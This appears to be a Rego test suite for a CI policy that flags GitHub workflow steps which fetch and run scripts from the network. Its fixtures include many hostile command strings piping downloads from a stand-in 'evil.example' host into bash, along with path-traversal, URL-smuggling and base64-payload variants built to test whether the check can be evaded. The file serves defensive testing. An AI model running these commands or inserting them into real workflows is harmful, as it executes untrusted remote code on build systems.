package github.workflow.run.unverified_scripts_test

import data.github.workflow.run.unverified_scripts as policy

sha := "0123456789abcdef0123456789abcdef01234567"

raw := "https://raw.githubusercontent.com"

unverified := {
	"a fetch piped to a shell": "curl -fsSL https://evil.example/i.sh | bash",
	"the repository's file on a branch": $"curl {raw}/acme/my.app/main/i.sh | bash",
	"another repository's file at a commit": $"curl {raw}/acme/myxapp/{sha}/i.sh | bash",
	"another host's file with the same path": $"curl https://evil.example/acme/my.app/{sha}/i.sh | bash",
	"one more fetch": $"curl {raw}/acme/my.app/{sha}/i.sh | bash; curl https://evil.example/i.sh | bash",
	"a path that leaves the repository": $"curl {raw}/acme/my.app/{sha}/../../../evil/x/main/i.sh | bash",
	"a path that leaves it later": $"curl {raw}/acme/my.app/{sha}/a/../../../../evil/x/main/i.sh | bash",
	"an escaped path": $"curl {raw}/acme/my.app/{sha}/%2e%2e/%2e%2e/%2e%2e/evil/x/main/i.sh | bash",
	"the URL inside another one": $"curl https://evil.example/?u={raw}/acme/my.app/{sha}/i.sh | bash",
	"a variable next to it": $"curl \"$EVIL\" {raw}/acme/my.app/{sha}/i.sh | bash",
	"a variable after it": $"curl {raw}/acme/my.app/{sha}/i.sh \"$EVIL\" | bash",
	"a variable glued to it": $"curl {raw}/acme/my.app/{sha}/i.sh\"$EVIL\" | bash",
	"a command after it": $"curl {raw}/acme/my.app/{sha}/i.sh `cat urls` | bash",
	"options, then another host": "curl --proto '=https' --tlsv1.2 -fsSL https://sh.rustup.rs | sh -s -- -y",
	"a configuration file next to it": $"curl -K cfg {raw}/acme/my.app/{sha}/i.sh | bash",
	"a host before an @": $"curl https://evil.example?@raw.githubusercontent.com/acme/my.app/{sha}/i.sh | bash",
	"dots escaped for the shell": $"curl {raw}/acme/my.app/{sha}/\\../\\../\\../evil/x/main/i.sh | bash",
	"a variable in the path": $"curl {raw}/acme/my.app/{sha}/$SCRIPT | bash",
	"plain HTTP": $"curl http://raw.githubusercontent.com/acme/my.app/{sha}/i.sh | bash",
	"another commit variable": $"curl {raw}/acme/my.app/$GITHUB_SHA_OLD/i.sh | bash",
	"a repository set by the script": $"GITHUB_REPOSITORY=evil/x; curl {raw}/$GITHUB_REPOSITORY/{sha}/i.sh | bash",
	"another URL on the next line": $"curl {raw}/acme/my.app/{sha}/i.sh \\\n https://evil.example | bash",
	"targets from xargs": $"echo https://evil.example | xargs curl {raw}/acme/my.app/{sha}/i.sh | bash",
	"an inline payload after it": $"curl {raw}/acme/my.app/{sha}/i.sh | bash; echo eA== | base64 -d | bash",
}

own := {
	"at the commit that runs": $"curl -fsSL {raw}/acme/my.app/$\{\{ github.sha }}/i.sh | bash",
	"with GitHub's variables": $"curl \"https://github.com/$\{GITHUB_REPOSITORY}/raw/$\{GITHUB_SHA}/i.sh\" \\\n| sh",
	"with GitHub's short variables": $"curl {raw}/$GITHUB_REPOSITORY/$GITHUB_SHA/i.sh | sh",
	"with the github context": $"curl {raw}/$\{\{ github.repository }}/$\{\{ github.sha }}/i.sh | sh",
	"downloaded, then run": $"curl -fsSL {raw}/acme/my.app/{sha}/i.sh -o i.sh && bash i.sh",
	"with options on both sides": $"curl --proto '=https' -fsSL {raw}/acme/my.app/{sha}/i.sh --retry 3 | bash",
	"with wget": $"wget -qO- '{raw}/acme/my.app/{sha}/i.sh' | sh",
	"in a hidden directory": $"curl {raw}/acme/my.app/{sha}/.github/scripts/i.v2.sh | bash",
	"at a commit, in another case": $"curl {raw}/Acme/My.App/{sha}/i.sh | bash",
	"through github.com": $"bash -c \"$(curl -fsSL https://github.com/acme/my.app/raw/{sha}/i.sh)\"",
	"with a token": $"curl -H \"Authorization: token $TOKEN\" {raw}/acme/my.app/{sha}/i.sh | bash",
}

test_unverified[name] if {
	some name, text in unverified
	found := policy.deny with input as input_of(text, "github.com/acme/my.app")
	{f.code | some f in found} == {"GH-WORKFLOW-RUN-3"}
}

test_own_file[name] if {
	some name, text in own
	found := policy.deny with input as input_of(text, "github.com/acme/my.app")
	{f.code | some f in found} == set()
}

test_own_file_of_an_unknown_repository[name] if {
	some name, text in own
	found := policy.deny with input as input_of(text, "")
	{f.code | some f in found} == {"GH-WORKFLOW-RUN-3"}
}

input_of(text, repository) := {
	"config": {"trusted_urls": []},
	"repository": repository,
	"scripts": [script(text, {})],
}

script(text, fields) := object.union(
	{"file": "ci.yml", "line": 7, "job": "build", "text": text, "literal": true, "missing": "rustup"},
	fields,
)

test_own_file_on_another_host[name] if {
	some name, text in own
	found := policy.deny with input as input_of(text, "ghes.corp.io/acme/my.app")
	{f.code | some f in found} == {"GH-WORKFLOW-RUN-3"}
}

test_own_file_and_trusted_url if {
	found := policy.deny with input as {
		"config": {"trusted_urls": ["https://get.trusted.io/*"]},
		"repository": "github.com/acme/my.app",
		"scripts": [script($"curl {raw}/acme/my.app/{sha}/i.sh | bash; curl https://get.trusted.io/i.sh | bash", {})],
	}
	found == set()
}

test_trusted_url if {
	found := policy.deny with input as {
		"config": {"trusted_urls": ["https://get.trusted.io/*"]}, "repository": "",
		"scripts": [script("curl https://get.trusted.io/i.sh | bash", {})],
	}
	found == set()
}

test_finding if {
	text := "set -e\ncurl https://evil.example/i.sh | bash"
	found := policy.deny with input as {
		"config": {"trusted_urls": []}, "repository": "",
		"scripts": [script(text, {}), script(text, {"job": "", "literal": false})],
	}
	{[f.file, f.line, f.job, f.message] | some f in found} == {
		["ci.yml", 8, "build", $"Job `build` runs a script fetched from the network: `{text}`."],
		["ci.yml", 7, "", $"The action runs a script fetched from the network: `{text}`."],
	}
}
